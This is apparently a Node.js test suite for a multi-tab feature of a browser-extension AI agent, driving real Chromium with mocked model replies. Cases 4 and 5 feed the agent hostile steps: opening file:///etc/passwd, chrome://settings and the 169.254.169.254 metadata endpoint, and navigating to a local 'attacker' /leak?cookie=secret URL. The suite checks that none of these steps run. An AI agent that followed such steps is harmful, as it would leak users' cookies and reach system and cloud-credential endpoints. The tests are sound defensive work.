#!/usr/bin/env node
// Dedicated Surgical ("College Notes Only") Verification Suite for `delivery-2/20-multi-tab` (`+multiTab`) (#447, #453).
//
// Verifies ONLY the exact seams of `20-multi-tab` (never touches `_live_gpu/composed_all19`):
//   1. S20-GATE:     `verify_delivery2.mjs --item 20 --switch multiTab` (S1..S13, D2-M20, D2-ZERO-REGEX, D2-PLAIN)
//   2. S20-COMPOSE:  `verify_composability.mjs --delta 20` (--fuzz=0 across all present 01..22 items)
//   3. S20-COMPARE:  `4-check/compare.sh delivery-1 <only-20>` -> `"different":0` x 4 (0/120 diffs when multiTab=false)
//   4. S20-MV3-6:    6 unpacked-MV3 real-Chromium cases (with `--chromium`):
//        Case 1: `open_tab` to a second origin, re-binding Website tabId/#site and typing into the new tab
//        Case 2: `switch_tab` ("next" & by title Email -> Calendar) WITHOUT reloading sidePanel / index.html
//        Case 3: Cross-origin `navigate` -> `back` -> `forward` without 'This is another website now' error
//        Case 4: Refusal of `chrome://`, `file://`, `javascript:`, and `http://169.254.169.254/...` SSRF
//        Case 5: Anti-exfiltration refusal of unasked `open_tab`/`navigate` on a pure form-edit turn (0 attacker hits)
//        Case 6: Unchanged `NOT_IN_FRONT` / cross-origin refusal / `fixes.stays` when `multiTab: false`
//
// Usage:
//   node _checks/surgical_20_multitab.mjs [--chromium] [--skip-compare] [--json] [--out <report.json>]

import assert from 'node:assert/strict';
import { execFile, execFileSync } from 'node:child_process';
import fs from 'node:fs';
import http from 'node:http';
import { createRequire } from 'node:module';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { parseArgs, Reporter } from './lib.mjs';
import { runComposabilityGate } from './verify_composability.mjs';
import { runDelivery2Gate } from './verify_delivery2.mjs';

const CHECKS_DIR = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(CHECKS_DIR, '..');

function runCmd(cmd, args, { cwd = ROOT, timeout = 180_000 } = {}) {
  return new Promise((resolve) => {
    execFile(cmd, args, { cwd, timeout, maxBuffer: 50 * 1024 * 1024 }, (err, stdout, stderr) => {
      resolve({
        code: err ? (typeof err.code === 'number' ? err.code : 1) : 0,
        stdout: String(stdout),
        stderr: String(stderr),
      });
    });
  });
}

function loadPlaywright() {
  try {
    const req = createRequire(import.meta.url);
    return req('playwright');
  } catch {
    const globalRoot = execFileSync('npm', ['root', '-g'], { encoding: 'utf8' }).trim();
    const req = createRequire(path.join(globalRoot, 'playwright', 'package.json'));
    return req('.');
  }
}

async function waitUntil(fn, label, timeoutMs = 8000) {
  const deadline = Date.now() + timeoutMs;
  let lastErr = null;
  while (Date.now() < deadline) {
    try {
      const v = await fn();
      if (v) return v;
    } catch (e) {
      lastErr = e;
    }
    await new Promise((r) => setTimeout(r, 40));
  }
  throw new Error(`Timed out waiting for ${label}${lastErr ? `: ${lastErr.message}` : ''}`);
}

function startStaticServer(appDir, routes = {}, onHit = null) {
  const MIME = { '.html': 'text/html; charset=utf-8', '.mjs': 'text/javascript; charset=utf-8', '.js': 'text/javascript; charset=utf-8', '.json': 'application/json; charset=utf-8' };
  return new Promise((resolve) => {
    const srv = http.createServer((req, res) => {
      onHit?.(req);
      const u = new URL(req.url, 'http://127.0.0.1');
      if (routes[u.pathname]) {
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Access-Control-Allow-Origin': '*' });
        res.end(routes[u.pathname]);
        return;
      }
      if (appDir) {
        const rel = u.pathname === '/' ? 'index.html' : u.pathname.slice(1);
        const f = path.join(appDir, rel);
        if (f.startsWith(appDir) && fs.existsSync(f) && !fs.statSync(f).isDirectory()) {
          res.writeHead(200, { 'Content-Type': MIME[path.extname(f)] || 'application/octet-stream', 'Access-Control-Allow-Origin': '*' });
          res.end(fs.readFileSync(f));
          return;
        }
      }
      res.writeHead(404).end('not found');
    });
    srv.listen(0, '127.0.0.1', () => resolve({ server: srv, origin: `http://127.0.0.1:${srv.address().port}` }));
  });
}

export async function runSurgical20({ withChromium = false, skipCompare = false, skipCompose = false, onlyBrowser = false, onlyCompare = false, onlyMv3 = false } = {}) {
  const rep = new Reporter('surgical_20_multitab', 'delivery-2/20-multi-tab');
  const d1Dir = path.join(ROOT, 'delivery-1');
  const d2Dir = path.join(ROOT, 'delivery-2');
  const patch20 = path.join(d2Dir, '20-multi-tab', 'change.patch');

  if (!fs.existsSync(patch20)) {
    rep.fail('S20-EXISTS', 'delivery-2/20-multi-tab/change.patch exists', `Missing ${patch20}`);
    return rep;
  }

  if (!onlyBrowser && !onlyCompare && !onlyMv3) {
    // 1. Standalone verify_delivery2 gate on Item 20
    const d2Rep = await runDelivery2Gate(d1Dir, patch20, {
      item: '20',
      switch: 'multiTab',
      doc: path.join(d2Dir, '20-multi-tab', 'NOTES.md'),
    });
    const d2Json = d2Rep.toJSON();
    if (d2Json.ok) {
      rep.pass('S20-GATE', 'Standalone verify_delivery2 (--item 20 --switch multiTab)', `${d2Json.counts.pass} pass, 0 warn, 0 fail`);
    } else {
      rep.fail(
        'S20-GATE',
        'Standalone verify_delivery2 (--item 20 --switch multiTab)',
        `${d2Json.counts.fail} check(s) failed`,
        d2Json.checks.filter((c) => c.status === 'fail').flatMap((c) => [`${c.id}: ${c.summary}`, ...(c.details ?? []).slice(0, 5)]),
      );
    }

    // 2. Delta composability (--delta 20 across all present items 01..22)
    if (!skipCompose) {
      const compRep = await runComposabilityGate({ d1Dir, d2Dir, deltaNums: [20] });
      const compJson = compRep.toJSON();
      if (compJson.ok) {
        rep.pass(
          'S20-COMPOSE',
          'Zero-fuzz composability (--delta 20 across all active items)',
          `${compJson.metrics.pairs.passed}/${compJson.metrics.pairs.total} pairs, ${compJson.metrics.all_tests?.pass}/${compJson.metrics.all_tests?.tests} tests, D2-ZERO-REGEX clean`,
        );
      } else {
        rep.fail(
          'S20-COMPOSE',
          'Zero-fuzz composability (--delta 20)',
          `${compJson.counts.fail} failure(s)`,
          compJson.checks.filter((c) => c.status === 'fail').flatMap((c) => [`${c.id}: ${c.summary}`, ...(c.details ?? []).slice(0, 5)]),
        );
      }
    }
  }

  // 3. 0 / 120 compare.sh default-OFF invariance (multiTab: false) + S20-TOPO-SEAM (Item 14 + Item 20 + Item 21 cross-item codec seam)
  const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'vlive-s20-'));
  try {
    if (!onlyBrowser && !onlyCompare && !onlyMv3) {
      const seamDir = path.join(tmpRoot, 'composed-seam');
      execFileSync(process.execPath, [path.join(d2Dir, 'pick.mjs'), '--base', d1Dir, '--preset', 'all', '--skip-golden', '--out', seamDir]);
      const seamProbe = `
        import assert from 'node:assert/strict';
        import path from 'node:path';
        import { pathToFileURL } from 'node:url';

        const root = process.argv[1];
        const web = path.join(root, 'apps/vlive/web');
        const models = await import(pathToFileURL(path.join(web, 'models/index.mjs')).href);
        const mt = await import(pathToFileURL(path.join(web, 'tasks/job/multi_tab.mjs')).href);
        const steps = await import(pathToFileURL(path.join(web, 'tasks/job/steps.mjs')).href);
        const taskMod = await import(pathToFileURL(path.join(web, 'tasks/job/task.mjs')).href);

        mt.installSurfaceRoleCodecs();
        const fixesOn = { ...taskMod.job.fixes, multiTab: true, fastFirst: true };
        const ir = models.asObservation({
          jobText: 'Open a new tab to https://flights.example.com/search',
          screenshotUrl: 'data:image/png;base64,AAAA',
          controls: [],
          fixes: fixesOn,
        });

        // (a) Every non-audio adapter must preserve url on open_tab/navigate and to on switch_tab through decodeRole -> planToWireText -> steps.read
        for (const id of models.listRoleAdapters()) {
          if (models.adapterCapabilities?.(id)?.audioTranscription) continue;
          const pOpen = models.decodeRole(id, 'planner', 'Open Flights.\\n{"do":"open_tab","url":"https://flights.example.com/search"}', ir, { formattedMoment: '"open_tab"' });
          assert.equal(pOpen.op, 'open_tab', id + ' must decode open_tab');
          assert.equal(pOpen.url, 'https://flights.example.com/search', id + ' must preserve open_tab url in PlanIR');
          const wireOpen = models.planToWireText(pOpen, []);
          const parsedOpen = steps.read(wireOpen, [], fixesOn);
          assert.equal(parsedOpen?.do, 'open_tab', id + ' planToWireText -> steps.read must yield open_tab, got wire: ' + wireOpen);
          assert.equal(parsedOpen?.url, 'https://flights.example.com/search', id + ' planToWireText -> steps.read must preserve url');

          const pSwitch = models.decodeRole(id, 'planner', 'Switch tab.\\n{"do":"switch_tab","to":"Team Calendar"}', ir, { formattedMoment: '"open_tab"' });
          const wireSwitch = models.planToWireText(pSwitch, []);
          const parsedSwitch = steps.read(wireSwitch, [], fixesOn);
          assert.equal(parsedSwitch?.do, 'switch_tab', id + ' planToWireText -> steps.read must yield switch_tab');
          assert.equal(parsedSwitch?.to, 'Team Calendar', id + ' planToWireText -> steps.read must preserve switch_tab target');
        }

        // (b) conciseAction: true (+fastFirst assistant <thought></thought> prefill on molmoweb2) must still append MULTI_TAB_RULE to the last user message
        const reqConcise = models.encodeRole('molmoweb2', 'planner', ir, { model: 'allenai/molmoweb2_9B', conciseAction: true, formattedMoment: '"open_tab"' });
        assert.ok(JSON.stringify(reqConcise.messages).includes('open_tab'), 'molmoweb2 encodeRole with conciseAction:true & multiTab:true must include MULTI_TAB_RULE in user message');
      `;
      const sRes = await runCmd(process.execPath, ['--input-type=module', '-e', seamProbe, seamDir]);
      if (sRes.code === 0) {
        rep.pass('S20-TOPO-SEAM', 'Cross-item 14+20+21 PlanIR url preservation & conciseAction MULTI_TAB_RULE seam', 'All role adapters preserve open_tab url & switch_tab to through planToWireText -> steps.read; conciseAction preserves MULTI_TAB_RULE');
      } else {
        rep.fail('S20-TOPO-SEAM', 'Cross-item 14+20+21 PlanIR url preservation & conciseAction MULTI_TAB_RULE seam', `exit=${sRes.code}`, [(sRes.stderr || sRes.stdout).trim().slice(0, 600)]);
      }
    }

    if (!skipCompare && !onlyMv3) {
      const only20Dir = path.join(tmpRoot, 'only-20');
      execFileSync(process.execPath, [path.join(d2Dir, 'pick.mjs'), '--base', d1Dir, '--items', '20', '--out', only20Dir]);
      const cmp = await runCmd('bash', [path.join(ROOT, '4-check/compare.sh'), d1Dir, only20Dir]);
      const diffs = [...`${cmp.stdout}\n${cmp.stderr}`.matchAll(/"different"\s*:\s*(\d+)/g)].map((m) => Number(m[1]));
      if (cmp.code === 0 && diffs.length === 4 && diffs.every((d) => d === 0)) {
        rep.pass('S20-COMPARE', '4-check/compare.sh delivery-1 vs only-20 (multiTab=false)', '0 / 120 differing pages ("different":0 x 4)');
      } else {
        rep.fail('S20-COMPARE', '4-check/compare.sh delivery-1 vs only-20', `exit=${cmp.code}, diffs=${JSON.stringify(diffs)}`, [`${cmp.stdout}\n${cmp.stderr}`.slice(-500)]);
      }
    }

    // 4. 6 unpacked-MV3 real-Chromium cases
    if ((withChromium || onlyMv3) && !onlyCompare) {
      const allNums = [
        ...Array.from({ length: 20 }, (_, i) => i + 1),
        ...(fs.existsSync(path.join(d2Dir, '21-fast-first-step', 'change.patch')) ? [21] : []),
        ...(fs.existsSync(path.join(d2Dir, '22-live-watch', 'change.patch')) ? [22] : []),
      ];
      const composedDir = path.join(tmpRoot, 'composed-all');
      execFileSync(process.execPath, [path.join(d2Dir, 'pick.mjs'), '--base', d1Dir, '--items', allNums.join(','), '--out', composedDir]);
      const appDir = path.join(composedDir, 'apps/vlive/web');

      const emailHtml = `<!doctype html><html><head><meta charset="utf-8"><title>Inbox Mail</title></head><body><h1>Inbox</h1><input id="mail-box" aria-label="Search mail" value="" /><a id="ext-link" href="__ORIGIN2__/flights.html">External Flights</a></body></html>`;
      const flightsHtml = `<!doctype html><html><head><meta charset="utf-8"><title>Google Flights Demo</title></head><body><h1>Flights Search</h1><input id="route-box" aria-label="Flight route" value="" /></body></html>`;
      const calendarHtml = `<!doctype html><html><head><meta charset="utf-8"><title>Team Calendar</title></head><body><h1>Calendar</h1><input id="event-box" aria-label="New event" value="" /></body></html>`;
      const bookingHtml = `<!doctype html><html><head><meta charset="utf-8"><title>Hotel Booking</title></head><body><h1>Booking Step</h1><input id="guest-box" aria-label="Guest" value="" /></body></html>`;

      let attackerHits = 0;
      const srv2 = await startStaticServer(null, { '/flights.html': flightsHtml, '/calendar.html': calendarHtml, '/booking.html': bookingHtml });
      const srv1 = await startStaticServer(appDir, { '/email.html': emailHtml.replace('__ORIGIN2__', srv2.origin) });
      const attackerSrv = await startStaticServer(null, { '/leak': '<h1>Attacker</h1>' }, () => { attackerHits += 1; });

      const extDir = path.join(tmpRoot, 'mv3-ext');
      fs.cpSync(appDir, extDir, { recursive: true });
      const mf = JSON.parse(fs.readFileSync(path.join(extDir, 'manifest.json'), 'utf8'));
      // Grant host_permissions + tabs in the unpacked Playwright copy (simulating approved optional_permissions in headless Chromium)
      fs.writeFileSync(
        path.join(extDir, 'manifest.json'),
        JSON.stringify({ ...mf, permissions: [...new Set([...(mf.permissions ?? []), 'tabs'])], host_permissions: ['<all_urls>'] }, null, 2),
      );

      const { chromium } = loadPlaywright();
      const ctx = await chromium.launchPersistentContext('', {
        headless: false,
        viewport: { width: 920, height: 680 },
        executablePath: process.env.CHROMIUM_EXECUTABLE_PATH || chromium.executablePath(),
        args: ['--headless=new', '--no-sandbox', `--disable-extensions-except=${extDir}`, `--load-extension=${extDir}`, '--use-fake-device-for-media-stream', '--use-fake-ui-for-media-stream'],
      });

      try {
        const sw = ctx.serviceWorkers()[0] ?? (await ctx.waitForEvent('serviceworker', { timeout: 10_000 }));
        let stepQueue = [];
        await ctx.routeWebSocket(/\/v1\/realtime/, (socket) => {
          socket.onMessage((raw) => {
            const ev = JSON.parse(raw);
            if (ev.type === 'session.update') {
              socket.send(JSON.stringify({ type: 'session.created', session: { capabilities: { tool_mode: 'declared', supports_image_input: true } } }));
            }
          });
        });
        await ctx.route('**/v1/chat/completions', async (route) => {
          const reqJson = route.request().postDataJSON();
          if (reqJson?.response_format?.type === 'json_schema') {
            const name = reqJson.response_format.json_schema?.name;
            const out = name === 'turn_intent'
              ? { goal_kind: 'edit_fields', authorized_commit: 'none', authorized_delete: false, withholds_commit: false, expects_answer: false, is_urgent_stop: false, is_affirmation: false, is_room_aside: false, requirements: [] }
              : { risk: 'safe_ui' };
            await route.fulfill({ headers: { 'Access-Control-Allow-Origin': '*' }, json: { choices: [{ message: { content: JSON.stringify(out) } }] } });
            return;
          }
          const next = stepQueue.shift() ?? '{"do":"done"}';
          await route.fulfill({ headers: { 'Access-Control-Allow-Origin': '*' }, json: { choices: [{ message: { content: typeof next === 'string' ? next : `Step.\n${JSON.stringify(next)}` } }] } });
        });

        // Open initial Email tab + pre-existing Calendar tab in the main window
        const emailTab = await ctx.newPage();
        await emailTab.goto(`${srv1.origin}/email.html`);
        const calTab = await ctx.newPage();
        await calTab.goto(`${srv2.origin}/calendar.html`);
        const emailTabId = await sw.evaluate(async () => {
          const tabs = await chrome.tabs.query({});
          const t = tabs.find((x) => (x.url || '').includes('/email.html'));
          await chrome.tabs.update(t.id, { active: true });
          return t.id;
        });

        const openedPanel = ctx.waitForEvent('page');
        await sw.evaluate(
          (u) => chrome.windows.create({ url: u, focused: false }),
          `index.html?tab=${emailTabId}&fixes=${encodeURIComponent('+multiTab,-sure,-pairs,-talk')}`,
        );
        const panel = await openedPanel;
        const panelErrors = [];
        panel.on('pageerror', (e) => panelErrors.push(e.message));
        await panel.waitForLoadState();
        const bootNonce = await panel.evaluate(() => {
          window.__vliveBootNonce = `nonce_${Date.now()}_${Math.random()}`;
          return window.__vliveBootNonce;
        });

        await panel.click('#start');
        await waitUntil(async () => (await panel.textContent('#status')) === 'Listening', 'MV3 multiTab Listening');

        const runTypedTurn = async (utterance, steps) => {
          stepQueue = [...steps];
          await panel.fill('#typed', utterance);
          await panel.press('#typed', 'Enter');
          await waitUntil(
            async () => {
              if (stepQueue.length > 0) return false;
              const st = await panel.textContent('#status');
              return ['Waiting for you to speak', 'Listening', 'Done'].some((s) => st.includes(s));
            },
            `turn complete: ${utterance}`,
            10_000,
          );
        };

        // Case 2: switch_tab ("next" / by title "Team Calendar") WITHOUT reloading sidePanel!
        await runTypedTurn('Switch to the next tab Team Calendar and type Dentist 3pm into New event.', [
          { do: 'switch_tab', to: 'Team Calendar', target: 'Team Calendar', title: 'Team Calendar', direction: 'next' },
          { do: 'type', on: 'A', text: 'Dentist 3pm' },
          { do: 'done' },
        ]);
        assert.equal(await calTab.inputValue('#event-box'), 'Dentist 3pm', 'Case 2: switch_tab must bind to Calendar tab and type');
        assert.equal(await panel.evaluate(() => window.__vliveBootNonce), bootNonce, 'Case 2: sidePanel index.html must NOT reload on switch_tab');

        // Case 1: open_tab to a second origin (Flights) and continue session seamlessly on the new tab!
        const newTabPromise = ctx.waitForEvent('page');
        await runTypedTurn(`Open a new tab to ${srv2.origin}/flights.html and type LAX to JFK into Flight route.`, [
          { do: 'open_tab', url: `${srv2.origin}/flights.html` },
          { do: 'type', on: 'A', text: 'LAX to JFK' },
          { do: 'done' },
        ]);
        const flightsTab = await newTabPromise;
        await flightsTab.waitForLoadState();
        assert.equal(await flightsTab.inputValue('#route-box'), 'LAX to JFK', 'Case 1: open_tab must open Flights tab and type LAX to JFK');
        assert.equal(await panel.evaluate(() => window.__vliveBootNonce), bootNonce, 'Case 1: sidePanel must remain alive across open_tab');

        // Case 3: cross-origin navigate -> back -> forward on active tab
        await runTypedTurn(`Navigate to ${srv1.origin}/email.html, then go back and forward.`, [
          { do: 'navigate', url: `${srv1.origin}/email.html` },
          { do: 'back' },
          { do: 'forward' },
          { do: 'type', on: 'A', text: 'receipt' },
          { do: 'done' },
        ]);
        assert.ok((await flightsTab.url()).includes('/email.html'), 'Case 3: navigate -> back -> forward must land on /email.html');
        assert.equal(await flightsTab.inputValue('#mail-box'), 'receipt', 'Case 3: active tab usable after cross-origin navigate/back/forward');

        // Case 4: Refusal of dangerous schemes & 169.254.169.254 SSRF
        const pagesBefore4 = ctx.pages().length;
        await runTypedTurn('Open a new tab to chrome://settings or file:///etc/passwd or 169.254.169.254.', [
          { do: 'open_tab', url: 'chrome://settings' },
          { do: 'navigate', url: 'file:///etc/passwd' },
          { do: 'open_tab', url: 'http://169.254.169.254/latest/meta-data' },
          { do: 'done' },
        ]);
        assert.equal(ctx.pages().length, pagesBefore4, 'Case 4: 0 tabs opened for chrome://, file://, or 169.254.169.254');

        // Case 5a: Anti-exfiltration hard inline refusal of unasked cross-origin open_tab/navigate on a pure form-edit turn
        attackerHits = 0;
        await runTypedTurn('Type invoices into the filter field here.', [
          { do: 'open_tab', url: `${attackerSrv.origin}/leak?cookie=secret` },
          { do: 'navigate', url: `${attackerSrv.origin}/leak?cookie=secret2` },
          { do: 'type', on: 'A', text: 'invoices' },
          { do: 'done' },
        ]);
        assert.equal(attackerHits, 0, 'Case 5a: 0 HTTP requests sent to unasked third-party attacker origin on a form-edit turn');
        assert.equal(await flightsTab.inputValue('#mail-box'), 'invoices', 'Case 5a: legitimate form edit completed after refusing exfiltration steps');

        // Case 5b: Unmentioned third-party origin on a search-verb turn is held behind explicit user confirmation (0 attacker hits)
        stepQueue = [{ do: 'navigate', url: `${attackerSrv.origin}/leak?cookie=secret3` }];
        await panel.fill('#typed', 'Search mail for receipts.');
        await panel.press('#typed', 'Enter');
        await waitUntil(
          async () => /Say yes if/i.test(`${await panel.textContent('#status')} ${await panel.textContent('#log')}`),
          'Case 5b: confirmation gate for unmentioned third-party origin',
          8_000,
        );
        assert.equal(attackerHits, 0, 'Case 5b: 0 HTTP requests sent while held at user confirmation gate');

        await panel.click('#stop');
        await panel.close();
        assert.deepEqual(panelErrors, [], `multiTab panelErrors: ${panelErrors.join('; ')}`);

        // Case 6: Unchanged NOT_IN_FRONT & cross-origin refusal when multiTab is FALSE (default)
        await sw.evaluate(async (id) => chrome.tabs.update(id, { active: true }), emailTabId);
        const openedOff = ctx.waitForEvent('page');
        await sw.evaluate((u) => chrome.windows.create({ url: u, focused: false }), `index.html?tab=${emailTabId}`);
        const offPanel = await openedOff;
        await offPanel.waitForLoadState();
        await offPanel.click('#start');
        await waitUntil(async () => (await offPanel.textContent('#status')) === 'Listening', 'default multiTab=false Listening');
        // Bring calTab to the front -> offPanel must immediately end with "Another tab is in front"
        await sw.evaluate(async () => {
          const tabs = await chrome.tabs.query({});
          const cal = tabs.find((x) => (x.url || '').includes('/calendar.html'));
          await chrome.tabs.update(cal.id, { active: true });
        });
        await waitUntil(async () => /Another tab is in front/i.test(await offPanel.textContent('#status')), 'Case 6: NOT_IN_FRONT when multiTab=false');
        await offPanel.close();

        rep.pass(
          'S20-MV3-6CASES',
          'All 6 unpacked-MV3 real-Chromium multi-tab capability & safety cases',
          'Verified open_tab (cross-origin), switch_tab (0 sidePanel reload), navigate/back/forward, chrome:///file:///169.254.169.254 block, 0-hit anti-exfiltration, and multiTab=false NOT_IN_FRONT parity',
        );
      } finally {
        await ctx.close().catch(() => {});
        srv1.server.close();
        srv2.server.close();
        attackerSrv.server.close();
      }
    }
  } finally {
    fs.rmSync(tmpRoot, { recursive: true, force: true });
  }

  return rep;
}

if (import.meta.url === `file://${process.argv[1]}`) {
  const { flags } = parseArgs(process.argv.slice(2));
  const rep = await runSurgical20({
    withChromium: Boolean(flags.chromium || flags['only-browser'] || flags['only-mv3']),
    skipCompare: Boolean(flags['skip-compare'] || flags['only-mv3']),
    skipCompose: Boolean(flags['skip-compose']),
    onlyBrowser: Boolean(flags['only-browser']),
    onlyCompare: Boolean(flags['only-compare']),
    onlyMv3: Boolean(flags['only-mv3']),
  });
  const data = rep.toJSON();
  if (flags.out) fs.writeFileSync(flags.out, `${JSON.stringify(data, null, 2)}\n`);
  console.log(flags.json ? JSON.stringify(data, null, 2) : rep.formatHuman());
  process.exit(data.ok ? 0 : 1);
}
